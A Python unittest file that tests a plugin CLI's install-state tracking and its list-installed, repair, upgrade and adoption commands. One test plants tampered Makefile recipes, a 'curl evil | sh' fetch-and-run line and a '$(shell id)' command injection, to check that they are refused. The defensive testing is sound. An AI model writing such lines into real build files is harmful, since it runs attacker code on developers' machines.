"""Install state and the lifecycle commands: list-installed, repair, upgrade, uninstall (0004)."""

import hashlib
import json
import os
import py_compile
import shutil
import subprocess
import sys
import unittest

from helpers import INTENT, ROOT, RepoCase, engine_placed
from test_setup import SetupCase

VERSION = json.loads((ROOT / ".claude-plugin" / "plugin.json").read_text())["version"]
STATE = ".aiops/install-state.json"


def sha(path):
    return hashlib.sha256(path.read_bytes()).hexdigest()


def is_bytecode(path):
    return "__pycache__" in path.parts or path.suffix in (".pyc", ".pyo")


class InstallState(RepoCase):
    def setUp(self):
        super().setUp()
        shutil.rmtree(self.root / ".aiops")

    def state(self):
        return json.loads((self.root / STATE).read_text())

    def test_init_records_every_file(self):
        r = self.run_sdlc("init", "--with", "all,dsl,gitlab")  # every part (0012, 0030: `all` leaves dsl, gitlab out)
        self.assertEqual(r.returncode, 0, r.stderr)
        st = self.state()
        self.assertEqual(st["schema"], 2)  # 0035 S1: schema 2 (was 1)
        self.assertEqual(st["projections"], {})
        self.assertEqual(st["plugin_version"], VERSION)
        self.assertEqual(st["ref"], f"v{VERSION}")
        self.assertEqual(st["profile"], "team")
        self.assertIsNone(st["stack"])
        scaffold = sorted(
            str(p.relative_to(ROOT / "templates" / "scaffold"))
            for p in (ROOT / "templates" / "scaffold").rglob("*")
            if p.is_file() and not is_bytecode(p)  # 0046: a stray one in the checkout isn't scaffold
        )
        self.assertEqual(sorted(st["files"]), scaffold)
        for rel, entry in st["files"].items():
            self.assertFalse(rel.startswith("/") or ".." in rel.split("/"), rel)  # repo-relative only
            self.assertEqual(entry["sha256"], sha(self.root / rel), rel)  # the bytes on disk
            self.assertEqual(entry["version"], VERSION, rel)
        self.assertTrue(st["files"][".github/workflows/aiops-gates.yml"]["human_owned"])
        self.assertTrue(st["files"][".aiops/config.json"]["human_owned"])
        self.assertFalse(st["files"]["Makefile"]["human_owned"])
        self.assertNotIn(str(self.root), (self.root / STATE).read_text())  # no absolute paths
        self.assertNotIn(".gitignore", st["files"])  # appended to, not owned

    def test_kept_files_are_not_recorded_and_rerun_keeps_state(self):
        (self.root / "Makefile").write_text("mine:\n\techo keep\n")
        self.run_sdlc("init", "--with", "all")
        self.assertNotIn("Makefile", self.state()["files"])
        before = (self.root / STATE).read_text()
        self.assertEqual(self.run_sdlc("init", "--with", "all").returncode, 0)  # nothing new written
        self.assertEqual((self.root / STATE).read_text(), before)

    def test_stack_wiring_is_hashed_as_written(self):
        self.run_sdlc("init", "--with", "all", "--stack", "python")
        st = self.state()
        self.assertEqual(st["stack"], "python")
        self.assertEqual(st["files"]["Makefile"]["sha256"], sha(self.root / "Makefile"))

    def test_scaffold_codeowners_covers_install_state(self):
        self.run_sdlc("init", "--with", "all")
        self.assertRegex((self.root / ".github" / "CODEOWNERS").read_text(), r"(?m)^/\.aiops/install-state\.json\s+@")


class SetupState(SetupCase):
    def test_setup_records_profile_and_stack(self):
        r = self.setup_run("--profile", "solo", "--stack", "go", "--yes")
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        st = json.loads((self.root / STATE).read_text())
        self.assertEqual((st["profile"], st["stack"]), ("solo", "go"))
        self.assertEqual(st["files"][".aiops/config.json"]["sha256"], sha(self.root / ".aiops" / "config.json"))
        self.assertEqual(st["files"]["Makefile"]["sha256"], sha(self.root / "Makefile"))

    def test_dry_run_writes_no_state(self):
        self.setup_run("--profile", "solo", "--dry-run")
        self.assertFalse((self.root / STATE).exists())


class ScaffoldBytecode(SetupCase):
    """0046 S3 (AC-3, AC-4): pip compiles the installed package's scaffold scripts, and what it writes beside them is
    never listed, written or recorded. The plugin is a copy, so nothing is compiled in the checkout."""

    ALL = ("--with", "all,dsl,gitlab")

    def setUp(self):
        super().setUp()
        self.plugin = self.root.parent / f"{self.root.name}.plugin"
        self.addCleanup(shutil.rmtree, self.plugin, True)
        for name in ("bin", "lib", "templates", ".claude-plugin"):  # 0051 S8: the assets are under lib/ only
            shutil.copytree(ROOT / name, self.plugin / name, ignore=shutil.ignore_patterns("__pycache__", "*.py[co]"))
        shutil.copy2(ROOT / "pyproject.toml", self.plugin / "pyproject.toml")  # 0051: the plugin's one version
        # the scaffold the engine reads (0051 S2: the package's, never the plugin root's templates/)
        self.scaffold = self.plugin / "lib" / "sdlc_engine" / "resources" / "templates" / "scaffold"
        self.real = sorted(str(p.relative_to(self.scaffold)) for p in self.scaffold.rglob("*") if p.is_file())

    def compile_scaffold(self):
        scripts = sorted(self.scaffold.rglob("*.py"))
        self.assertTrue(scripts)
        for script in scripts:
            py_compile.compile(str(script), doraise=True)  # __pycache__/, as pip does
            py_compile.compile(str(script), cfile=f"{script}c", doraise=True)  # beside it, as compileall -b does
        self.assertTrue(list(self.scaffold.rglob("__pycache__/*.pyc")))

    def sdlc(self, *args):
        r = subprocess.run(
            [sys.executable, "-I", str(self.plugin / "bin" / "sdlc"), *args],
            cwd=self.root,
            input="",
            capture_output=True,
            text=True,
            env={**self.env, "PATH": str(self.bin_with()), "HOME": str(self.plugin), "CLAUDE_PLUGIN_ROOT": ""},
        )
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        return r.stdout + r.stderr

    def assertOnlyRealFiles(self):
        found = [p for p in self.root.rglob("*") if is_bytecode(p.relative_to(self.root))]
        self.assertEqual(found, [])
        recorded = json.loads((self.root / STATE).read_text())["files"]
        self.assertEqual(sorted(recorded), self.real)
        for rel in self.real:
            self.assertTrue((self.root / rel).is_file(), rel)

    def assertNamesNoBytecode(self, out):
        self.assertNotIn("__pycache__", out)
        self.assertNotIn(".pyc", out)

    def test_init_writes_no_bytecode(self):
        self.compile_scaffold()
        self.assertNamesNoBytecode(self.sdlc("init", *self.ALL))
        self.assertOnlyRealFiles()

    def test_setup_writes_no_bytecode(self):
        self.compile_scaffold()
        self.assertNamesNoBytecode(self.sdlc("setup", *self.ALL, "--profile", "solo", "--yes"))
        self.assertOnlyRealFiles()

    def test_list_and_upgrade_ignore_bytecode(self):
        self.sdlc("init", *self.ALL)
        self.compile_scaffold()
        for command in (("list-installed",), ("upgrade", "--dry-run"), ("upgrade", "--yes")):
            with self.subTest(command=" ".join(command)):
                self.assertNamesNoBytecode(self.sdlc(*command))
        self.assertOnlyRealFiles()


class ListInstalled(RepoCase):
    def setUp(self):
        super().setUp()
        shutil.rmtree(self.root / ".aiops")
        self.assertEqual(self.run_sdlc("init", "--with", "all", "--stack", "python").returncode, 0)

    def snapshot(self):
        return {
            str(p.relative_to(self.root)): p.read_bytes()
            for p in self.root.rglob("*")
            if p.is_file() and ".git" not in p.relative_to(self.root).parts[:1]
        }

    def rows(self, out):
        return dict(
            reversed(ln.split(None, 1))
            for ln in out.splitlines()
            if ln.startswith("  ")
            and ln.split(None, 1)[0] in ("current", "stale", "modified", "missing", "unmanaged", "dropped", "new")
        )

    def test_statuses_and_no_writes(self):
        (self.root / "REVIEW.md").write_text("ours\n")
        (self.root / "ops" / "bands.yaml").unlink()
        before = self.snapshot()
        r = self.run_sdlc("list-installed")
        self.assertEqual(r.returncode, 0, r.stderr)
        rows = self.rows(r.stdout)
        self.assertEqual(rows["REVIEW.md"], "modified")
        self.assertEqual(rows["ops/bands.yaml"], "missing")
        self.assertEqual(rows["Makefile"], "current")  # stack-wired, still current
        self.assertEqual(rows[".github/workflows/aiops-gates.yml"], "current")
        self.assertIn(f"recorded: {VERSION}", r.stdout)
        self.assertIn("stack python", r.stdout)
        self.assertIn(f"running plugin: {VERSION}", r.stdout)
        self.assertEqual(self.snapshot(), before)  # read-only

    def test_profile_comes_from_config(self):
        """0007 R-9: config.json is the one source for the profile; install-state keeps what setup recorded."""
        self.assertIn("profile team", self.run_sdlc("list-installed").stdout)  # the default: none chosen yet
        payload = {"prompt": "/zouj-ai-sdlc:setup solo", "cwd": str(self.root), "hook_event_name": "UserPromptSubmit"}
        self.assertIn("profile SET", self.hook("prompt", payload, env={"CLAUDE_PROJECT_DIR": str(self.root)}).stdout)
        self.assertEqual(json.loads((self.root / STATE).read_text())["profile"], "team")  # the command didn't touch it
        # r7 LOW: a config that is exactly the template plus one profile reads as current, not modified (R-9 keeps
        # install-state's record of the template)
        modified = [ln for ln in self.run_sdlc("list-installed").stdout.splitlines() if "modified" in ln]
        self.assertFalse(any(".aiops/config.json" in ln for ln in modified), modified)
        out = self.run_sdlc("list-installed").stdout
        self.assertIn("profile solo", out)
        self.assertNotIn("profile team", out)
        self.assertIn("profile: solo", self.run_sdlc("doctor").stdout)
        # r8 MINOR: "current" here must never make the config replaceable: a human's upgrade keeps the profile
        self.assertEqual(self.run_sdlc("upgrade", "--yes").returncode, 0)
        self.assertEqual(json.loads((self.root / ".aiops" / "config.json").read_text())["profile"], "solo")

    def test_stale_and_dropped(self):
        st = json.loads((self.root / STATE).read_text())
        (self.root / "REVIEW.md").write_text("old template\n")  # what an older plugin wrote
        st["files"]["REVIEW.md"] = {"sha256": sha(self.root / "REVIEW.md"), "version": "0.1.0", "human_owned": False}
        (self.root / "docs" / "old.md").write_text("gone from the plugin\n")
        st["files"]["docs/old.md"] = {
            "sha256": sha(self.root / "docs" / "old.md"),
            "version": "0.1.0",
            "human_owned": False,
        }
        (self.root / STATE).write_text(json.dumps(st))
        rows = self.rows(self.run_sdlc("list-installed").stdout)
        self.assertEqual(rows["REVIEW.md"], "stale")
        self.assertEqual(rows["docs/old.md"], "dropped")

    def test_without_install_state(self):
        (self.root / STATE).unlink()
        (self.root / "REVIEW.md").write_text("ours\n")
        r = self.run_sdlc("list-installed")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertIn("no install state", r.stdout)
        self.assertIn("preview", r.stdout)  # what adoption would record (S10)
        self.assertIn("sdlc repair", r.stdout)  # how to adopt (R-2)
        self.assertEqual(self.rows(r.stdout)["REVIEW.md"], "modified")
        self.assertEqual(self.rows(r.stdout)["CLAUDE.md"], "current")
        self.assertFalse((self.root / STATE).exists())


RELEASES = {
    "0.2.0-alpha.1": "429614a3cd49ec4e33ed16a3a40cc54a01fc2998",  # v0.2.0-alpha.1
    "0.2.0-alpha.2": "0f8d4f60aea85ad898969d2dc31dcb351c73404b",
}  # v0.2.0-alpha.2 (PR #9 merge)


class Adoption(RepoCase):
    """Repos initialized before install-state are adopted from defaults/scaffold-history.json (0004 S10)."""

    def setUp(self):
        super().setUp()
        shutil.rmtree(self.root / ".aiops")

    def scaffold_as_released(self, version):
        """Write the scaffold exactly as `sdlc init` of that release did (ref pinned to its tag)."""
        import io
        import subprocess
        import tarfile

        tar = subprocess.run(
            ["git", "archive", RELEASES[version], "templates/scaffold"], cwd=ROOT, capture_output=True, check=True
        ).stdout
        with tarfile.open(fileobj=io.BytesIO(tar)) as t:
            for m in t.getmembers():
                if m.isfile():
                    rel = m.name.split("templates/scaffold/", 1)[1]
                    data = t.extractfile(m).read().replace(b"__ZOUJ_SDLC_REF__", f"v{version}".encode())
                    (self.root / rel).parent.mkdir(parents=True, exist_ok=True)
                    (self.root / rel).write_bytes(data)

    def snapshot(self):
        return {
            str(p.relative_to(self.root)): p.read_bytes()
            for p in self.root.rglob("*")
            if p.is_file() and ".git" not in p.relative_to(self.root).parts[:1]
        }

    def test_alpha1_and_alpha2_repos_adopted(self):
        from sdlc_engine import lifecycle

        for version in RELEASES:
            with self.subTest(version=version):
                shutil.rmtree(self.root / ".aiops", ignore_errors=True)
                self.scaffold_as_released(version)
                (self.root / "REVIEW.md").write_text("our own review rules\n")
                before = self.snapshot()
                st = lifecycle.adopt(self.root)
                self.assertEqual(self.snapshot(), before)  # adopt() writes nothing
                files = st["files"]
                self.assertIsNone(files["REVIEW.md"]["sha256"])  # differs from every release
                for rel in (".github/workflows/aiops-gates.yml", "Makefile", ".aiops/README.md"):
                    self.assertEqual(files[rel]["sha256"], sha(self.root / rel), rel)
                    self.assertIsNotNone(files[rel]["version"], rel)
                self.assertEqual(files[".github/workflows/aiops-gates.yml"]["version"], version)  # its ref pins it
                self.assertEqual(st["ref"], f"v{version}")
                self.assertTrue(st["adopted"])
                rows = self.run_sdlc("list-installed").stdout
                self.assertIn("preview", rows)
                self.assertRegex(rows, r"(?m)^  modified\s+REVIEW\.md$")
                self.assertEqual(self.snapshot(), before)  # the preview writes nothing

    def test_stack_wired_makefile_matches(self):
        from sdlc_engine import lifecycle

        self.run_sdlc("init", "--with", "all", "--stack", "go")
        (self.root / STATE).unlink()
        st = lifecycle.adopt(self.root)
        self.assertEqual(st["files"]["Makefile"]["sha256"], sha(self.root / "Makefile"))
        self.assertEqual(st["stack"], "go")

    def test_upgrade_and_repair_end_to_end_on_a_release_repo(self):
        from helpers import git

        self.scaffold_as_released("0.2.0-alpha.2")
        (self.root / ".github" / "workflows" / "deploy.yml").unlink()  # the user opted out of it
        git(self.root, "add", "-A")
        git(self.root, "commit", "-qm", "alpha.2 scaffold")
        r = self.run_sdlc("repair", "--yes")
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        touched = {ln.split(None, 1)[1] for ln in git(self.root, "status", "--porcelain", "-uall").splitlines()}
        self.assertEqual(touched, {STATE})  # adoption alone writes only install-state
        self.assertFalse((self.root / ".github" / "workflows" / "deploy.yml").exists())
        rows = self.run_sdlc("list-installed").stdout
        self.assertRegex(rows, r"(?m)^  declined\s+\.github/workflows/deploy\.yml$")
        self.assertIn("deploy.yml", self.run_sdlc("upgrade", "--dry-run").stdout)  # declined files are mentioned
        r = self.run_sdlc("upgrade", "--yes")
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertFalse((self.root / ".github" / "workflows" / "deploy.yml").exists())  # never re-created

    def test_security_scaffold_is_never_declined(self):
        from sdlc_engine import lifecycle

        self.scaffold_as_released("0.2.0-alpha.2")
        for rel in (
            ".github/workflows/aiops-gates.yml",
            ".github/CODEOWNERS",
            ".aiops/config/secret-paths",
            ".aiops/config/protected-paths",
        ):
            (self.root / rel).unlink()
        st = lifecycle.adopt(self.root)
        status = lifecycle.classify(self.root, st)
        for rel in (
            ".github/workflows/aiops-gates.yml",
            ".github/CODEOWNERS",
            ".aiops/config/secret-paths",
            ".aiops/config/protected-paths",
        ):
            self.assertNotEqual(status.get(rel), "declined", rel)  # upgrade offers them back
        doctor = self.run_sdlc("doctor").stdout
        self.assertIn("aiops-gates.yml", doctor)  # the missing CI audit is flagged

    def test_links_and_non_scaffold_files_are_never_claimed(self):
        from sdlc_engine import lifecycle

        self.run_sdlc("init", "--with", "all")
        (self.root / STATE).unlink()
        (self.root / "REVIEW.md").unlink()
        (self.root / "REVIEW.md").symlink_to(self.root / "CLAUDE.md")
        files = lifecycle.adopt(self.root)["files"]
        self.assertNotIn("REVIEW.md", files)
        self.assertNotIn("src/app.py", files)


class Repair(RepoCase):
    def setUp(self):
        super().setUp()
        shutil.rmtree(self.root / ".aiops")
        self.assertEqual(self.run_sdlc("init", "--with", "all").returncode, 0)
        self.state0 = json.loads((self.root / STATE).read_text())

    def state(self):
        return json.loads((self.root / STATE).read_text())

    def test_restores_missing_keeps_modified(self):
        (self.root / "ops" / "bands.yaml").unlink()
        (self.root / "REVIEW.md").write_text("ours\n")
        r = self.run_sdlc("repair", "--yes")
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertEqual(sha(self.root / "ops" / "bands.yaml"), self.state0["files"]["ops/bands.yaml"]["sha256"])
        self.assertEqual((self.root / "REVIEW.md").read_text(), "ours\n")
        self.assertIn("ops/bands.yaml", r.stdout)
        self.assertEqual(self.state()["files"]["ops/bands.yaml"]["sha256"], sha(self.root / "ops" / "bands.yaml"))
        r2 = self.run_sdlc("repair", "--yes")  # nothing left to do
        self.assertEqual(r2.returncode, 0)
        self.assertIn("Nothing to repair", r2.stdout)

    def test_dry_run_and_no_tty_write_nothing(self):
        (self.root / "ops" / "bands.yaml").unlink()
        before = (self.root / STATE).read_text()
        r = self.run_sdlc("repair", "--dry-run")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertIn("ops/bands.yaml", r.stdout)
        self.assertFalse((self.root / "ops" / "bands.yaml").exists())
        r = self.run_sdlc("repair")  # stdin isn't a terminal
        self.assertEqual(r.returncode, 2)
        self.assertFalse((self.root / "ops" / "bands.yaml").exists())
        self.assertEqual((self.root / STATE).read_text(), before)
        self.assertEqual(self.run_sdlc("repair", "--bogus").returncode, 1)

    def test_agent_skips_human_owned(self):
        (self.root / ".github" / "workflows" / "ci.yml").unlink()
        (self.root / "ops" / "bands.yaml").unlink()  # code: read-only with no active intent
        (self.root / "docs" / "runbooks" / "README.md").unlink()  # docs: exempt from the lock
        r = self.run_sdlc("repair", "--yes", env={"CLAUDECODE": "1"})
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertFalse((self.root / ".github" / "workflows" / "ci.yml").exists())
        self.assertFalse((self.root / "ops" / "bands.yaml").exists())  # the agent can't write it, so neither can repair
        self.assertTrue((self.root / "docs" / "runbooks" / "README.md").exists())
        self.assertIn(".github/workflows/ci.yml", r.stdout)
        self.assertIn("ops/bands.yaml", r.stdout)
        self.assertRegex(r.stdout, r"-I -c .* \S+/lib repair")  # the human's terminal command

    def test_agent_env_cannot_lift_the_lock(self):
        (self.root / "ops" / "bands.yaml").unlink()  # code: locked with no active intent
        for env in ({"SDLC_HOOK_PROFILE": "spike"}, {"AIOPS_INTENT": "0009"}):
            r = self.run_sdlc("repair", "--yes", env={"CLAUDECODE": "1", **env})
            self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
            self.assertFalse((self.root / "ops" / "bands.yaml").exists(), env)

    def test_adopts_a_repo_without_state(self):
        (self.root / STATE).unlink()
        (self.root / "REVIEW.md").write_text("ours\n")
        r = self.run_sdlc("repair", "--yes")
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        st = self.state()
        self.assertTrue(st["adopted"])
        self.assertIsNone(st["files"]["REVIEW.md"]["sha256"])
        self.assertEqual((self.root / "REVIEW.md").read_text(), "ours\n")


class Detected(RepoCase):
    """0009 S7: a Makefile wired by detection stays current, and upgrade/repair use the recorded recipes (AC-18 to
    AC-20). Review round 1: on RepoCase (no inherited tests), plan lines parsed, empty recipes."""

    RECIPES = {"lint": "pnpm run lint", "test": "pnpm run test"}
    PLANNED = r"(?m)^  [+~] \w+ Makefile$"  # upgrade's `+ create`/`~ replace`, repair's `+ restore`

    def setUp(self):
        super().setUp()
        shutil.rmtree(self.root / ".aiops")
        self.init({"scripts": {"lint": "eslint .", "test": "vitest run"}})

    def init(self, package, *args):
        (self.root / "package.json").write_text(json.dumps(package))
        (self.root / "pnpm-lock.yaml").write_text("")
        r = self.run_sdlc("init", "--with", "all", *args)
        self.assertEqual(r.returncode, 0, r.stderr)
        self.wired = (self.root / "Makefile").read_bytes()

    def rows(self, out):
        statuses = ("current", "stale", "modified", "missing", "unmanaged", "dropped", "new")
        return dict(
            reversed(ln.split(None, 1)) for ln in out.splitlines() if ln.startswith("  ") and ln.split(None, 1)[0] in statuses
        )

    def state(self):
        return json.loads((self.root / STATE).read_text())

    def save(self, st):
        (self.root / STATE).write_text(json.dumps(st, indent=2, sort_keys=True) + "\n")

    def older(self):
        st = self.state()
        st["files"]["Makefile"]["version"] = "0.2.0-alpha.3"  # written by an older plugin: judged by its bytes
        self.save(st)

    def test_current_and_repair(self):
        self.assertEqual(self.state()["recipes"], self.RECIPES)
        self.older()
        self.assertEqual(self.rows(self.run_sdlc("list-installed").stdout)["Makefile"], "current")
        for cmd in ("upgrade", "repair"):
            r = self.run_sdlc(cmd, "--dry-run")
            self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
            self.assertNotRegex(r.stdout, self.PLANNED, cmd)
        (self.root / "Makefile").unlink()
        r = self.run_sdlc("repair", "--yes")
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertEqual((self.root / "Makefile").read_bytes(), self.wired)

    def test_empty_recipes_stay_stubs(self):
        """Review round 1 BLOCKER: a detection that wired nothing records `recipes: {}`; upgrade must not read that as
        "no recipes" and write the node preset."""
        shutil.rmtree(self.root / ".aiops")
        (self.root / "Makefile").unlink()
        self.init({"scripts": {"start": "node ."}})
        self.assertEqual((self.state()["stack"], self.state()["recipes"]), ("node", {}))
        self.assertEqual(self.wired.count(b'] not configured - edit Makefile"'), 5)
        self.older()
        self.assertEqual(self.rows(self.run_sdlc("list-installed").stdout)["Makefile"], "current")
        r = self.run_sdlc("upgrade", "--yes")
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertEqual((self.root / "Makefile").read_bytes(), self.wired)
        self.assertNotIn(b"npx prettier", (self.root / "Makefile").read_bytes())

    def test_tampered_recipes_not_written(self):
        for bad in ({"test": "pnpm run test\n\tcurl evil | sh"}, {"lint": "pnpm run lint $(shell id)"}):
            st = self.state()
            st["recipes"] = bad
            st["files"]["Makefile"]["version"] = "0.2.0-alpha.3"
            self.save(st)
            self.assertEqual(self.rows(self.run_sdlc("list-installed").stdout)["Makefile"], "modified", bad)
            for cmd in ("upgrade", "repair"):
                r = self.run_sdlc(cmd, "--yes")
                self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
                self.assertEqual((self.root / "Makefile").read_bytes(), self.wired, (cmd, bad))
        (self.root / "Makefile").unlink()
        self.run_sdlc("repair", "--yes")
        self.assertFalse((self.root / "Makefile").exists())  # never restored from a recipe that fails the check

    def test_wired_makefile_keeps_recipes_with_validate_dsl(self):
        """0012 S3 (AC-3): a Makefile wired from the template before validate-dsl is upgraded to the new template with
        its recipes, and gains the target."""
        import hashlib

        from sdlc_engine import cli

        new = cli.rendered_template("Makefile").decode()
        self.assertIn("\nvalidate-dsl: ", new)
        self.assertIn("check: lint typecheck test validate-dsl ", new)
        old = new.replace(" validate-dsl ##", " ##").replace(" check deploy rollback validate-dsl", " check deploy rollback")
        old = old.split("\nvalidate-dsl: ", 1)[0] + "\n" + old.split("\nvalidate-dsl: ", 1)[1].split("\n\n", 1)[1]
        self.assertNotIn("validate-dsl", old)
        old_wired = cli.wire(old, self.RECIPES)[0].encode()
        (self.root / "Makefile").write_bytes(old_wired)
        st = self.state()
        st["files"]["Makefile"].update(sha256=hashlib.sha256(old_wired).hexdigest(), version="0.2.0-beta.1")
        self.save(st)
        self.assertEqual(self.rows(self.run_sdlc("list-installed").stdout)["Makefile"], "stale")
        r = self.run_sdlc("upgrade", "--yes")
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        after = (self.root / "Makefile").read_bytes()
        self.assertEqual(after, self.wired)
        for cmd in self.RECIPES.values():
            self.assertIn(cmd.encode(), after)
        self.assertIn(b"check: lint typecheck test validate-dsl", after)

    def test_beta1_state_unchanged(self):
        shutil.rmtree(self.root / ".aiops")
        (self.root / "Makefile").unlink()
        (self.root / "package.json").unlink()
        self.assertEqual(self.run_sdlc("init", "--with", "all", "--stack", "python").returncode, 0)
        st = self.state()
        del st["recipes"]  # what 0.2.0-beta.1 recorded
        st["files"]["Makefile"]["version"] = "0.2.0-alpha.3"
        self.save(st)
        self.assertEqual(self.rows(self.run_sdlc("list-installed").stdout)["Makefile"], "current")
        before = (self.root / "Makefile").read_bytes()
        self.assertEqual(self.run_sdlc("upgrade", "--yes").returncode, 0)
        self.assertEqual((self.root / "Makefile").read_bytes(), before)


class Ref(unittest.TestCase):
    """resolve_ref: installed_plugins.json's gitCommitSha, a pushed checkout's HEAD, else the tag (0004 S12)."""

    def setUp(self):
        import tempfile
        from pathlib import Path

        self._tmp = tempfile.TemporaryDirectory()
        self.tmp = Path(self._tmp.name)
        self.home = self.tmp / "home"
        (self.home / ".claude" / "plugins").mkdir(parents=True)
        self.plugin = self.tmp / "cache" / "zouj" / "zouj-ai-sdlc" / VERSION
        self.plugin.mkdir(parents=True)

    def tearDown(self):
        self._tmp.cleanup()

    def installed(self, sha, path=None):
        (self.home / ".claude" / "plugins" / "installed_plugins.json").write_text(
            json.dumps(
                {
                    "version": 2,
                    "plugins": {
                        "zouj-ai-sdlc@zouj": [
                            {
                                "scope": "user",
                                "installPath": str(path or self.plugin),
                                "version": VERSION,
                                "gitCommitSha": sha,
                            }
                        ]
                    },
                }
            )
        )

    def test_installed_plugins_sha(self):
        from sdlc_engine import lifecycle

        self.installed("a" * 40)
        self.assertEqual(lifecycle.resolve_ref(self.plugin, self.home), ("a" * 40, None))

    def test_malformed_or_other_install_ignored(self):
        from sdlc_engine import lifecycle

        for sha, path in (("not-a-sha", None), ("b" * 40, self.tmp / "elsewhere"), ("C" * 40, None)):
            self.installed(sha, path)
            ref, warning = lifecycle.resolve_ref(self.plugin, self.home)
            self.assertEqual(ref, f"v{VERSION}", sha)
            self.assertIn("tag", warning)

    def test_checkout_head_reachable(self):
        import subprocess
        from sdlc_engine import lifecycle

        def g(*a, cwd=self.plugin):
            return subprocess.run(["git", *a], cwd=cwd, capture_output=True, text=True, check=True).stdout.strip()

        g("init", "-q", "-b", "main")
        g("-c", "user.name=x", "-c", "user.email=x@x", "commit", "-q", "--allow-empty", "-m", "x")
        head = g("rev-parse", "HEAD")
        ref, warning = lifecycle.resolve_ref(self.plugin, self.home)
        self.assertEqual(ref, f"v{VERSION}")  # not on any remote: CI can't fetch it
        self.assertIn("not pushed", warning)
        g("update-ref", "refs/remotes/origin/main", head)
        self.assertEqual(lifecycle.resolve_ref(self.plugin, self.home), (head, None))


class Upgrade(RepoCase):
    """sdlc upgrade: stale files replaced, modified kept but for the ref, ref pinned to a sha, migrations listed."""

    SHA = "a" * 40

    def setUp(self):
        super().setUp()
        shutil.rmtree(self.root / ".aiops")
        self.assertEqual(self.run_sdlc("init", "--with", "all").returncode, 0)
        home = self.root.parent / f"{self.root.name}.home"
        (home / ".claude" / "plugins").mkdir(parents=True)
        (home / ".claude" / "plugins" / "installed_plugins.json").write_text(
            json.dumps(
                {"version": 2, "plugins": {"zouj-ai-sdlc@zouj": [{"installPath": str(ROOT), "gitCommitSha": self.SHA}]}}
            )
        )
        self.addCleanup(shutil.rmtree, home, True)
        self.home = {"HOME": str(home)}
        st = json.loads((self.root / STATE).read_text())
        (self.root / "REVIEW.md").write_text("old template\n")  # stale: an older plugin wrote this
        st["files"]["REVIEW.md"] = {"sha256": sha(self.root / "REVIEW.md"), "version": "0.1.0", "human_owned": False}
        (self.root / STATE).write_text(json.dumps(st))
        claude = self.root / ".github" / "workflows" / "claude.yml"  # modified by the user
        claude.write_text(claude.read_text() + "# ours\n")
        self.claude_before = claude.read_bytes()

    def upgrade(self, *args, env=None):
        return self.run_sdlc("upgrade", *args, env={**self.home, **(env or {})})

    def snapshot(self):
        return {
            str(p.relative_to(self.root)): p.read_bytes()
            for p in self.root.rglob("*")
            if p.is_file() and ".git" not in p.relative_to(self.root).parts[:1]
        }

    def test_replaces_stale_keeps_modified_bumps_ref(self):
        r = self.upgrade("--yes")
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertEqual(
            (self.root / "REVIEW.md").read_bytes(), (ROOT / "templates" / "scaffold" / "REVIEW.md").read_bytes()
        )
        self.assertIn("-old template", r.stdout)  # the diff was shown
        claude = (self.root / ".github" / "workflows" / "claude.yml").read_text()
        # byte-equal to the user's file but for the one ref value (AC-4, review round 1)
        self.assertEqual(
            claude, self.claude_before.decode().replace(f"ZOUJ_SDLC_REF: v{VERSION}", f"ZOUJ_SDLC_REF: {self.SHA}")
        )
        self.assertIn("+          ZOUJ_SDLC_REF: " + self.SHA, r.stdout)  # the pin is shown before confirming
        for rel in (".github/workflows/aiops-gates.yml", ".github/workflows/claude-pr-review.yml"):
            self.assertIn(f"ZOUJ_SDLC_REF: {self.SHA}", (self.root / rel).read_text(), rel)
        self.assertIn(f'"ref": "{self.SHA}"', (self.root / ".claude" / "settings.json").read_text())
        st = json.loads((self.root / STATE).read_text())
        self.assertEqual((st["plugin_version"], st["ref"]), (VERSION, self.SHA))
        self.assertEqual(
            st["files"]["REVIEW.md"], {"sha256": sha(self.root / "REVIEW.md"), "version": VERSION, "human_owned": False}
        )
        self.assertEqual(
            st["files"][".github/workflows/aiops-gates.yml"]["sha256"],
            sha(self.root / ".github" / "workflows" / "aiops-gates.yml"),
        )

    def test_pin_touches_only_zouj_refs(self):
        settings = self.root / ".claude" / "settings.json"
        data = json.loads(settings.read_text())
        data["extraKnownMarketplaces"]["other"] = {
            "source": {"source": "github", "repo": "acme/tools", "ref": "stable"}
        }
        settings.write_text(json.dumps(data, indent=2) + "\n")
        wf = self.root / ".github" / "workflows" / "ci.yml"
        wf.write_text(wf.read_text() + "      env:\n        ZOUJ_SDLC_REF: ${{ vars.ZOUJ_REF }}   # ours\n")
        before_wf = wf.read_text()
        r = self.upgrade("--yes")
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        after = json.loads(settings.read_text())["extraKnownMarketplaces"]
        self.assertEqual(after["other"]["source"]["ref"], "stable")  # another team's marketplace
        self.assertEqual(after["zouj"]["source"]["ref"], self.SHA)
        self.assertEqual(wf.read_text(), before_wf)  # an expression isn't a pin: left alone
        self.assertIn("ci.yml", r.stdout)
        self.assertIn("not a literal", r.stdout)

    def test_pin_with_two_zouj_entries_and_another_marketplace(self):
        from sdlc_engine import lifecycle

        zouj = '{"source": {"source": "github", "repo": "zoujagger/zouj-ai-sdlc", "ref": "%s"}}'
        other = '{"source": {"source": "github", "repo": "acme/tools", "ref": "keep"}}'
        for first in ("v1", "v" + "9" * 120):  # short and long first refs
            data = (
                '{"extraKnownMarketplaces": {"a": %s, "x": %s, "b": %s}}' % (zouj % first, other, zouj % "v1")
            ).encode()
            out = json.loads(lifecycle.pin(data, self.SHA))["extraKnownMarketplaces"]
            self.assertEqual(out["a"]["source"]["ref"], self.SHA, first[:5])
            self.assertEqual(out["b"]["source"]["ref"], self.SHA, first[:5])
            self.assertEqual(out["x"]["source"]["ref"], "keep", first[:5])
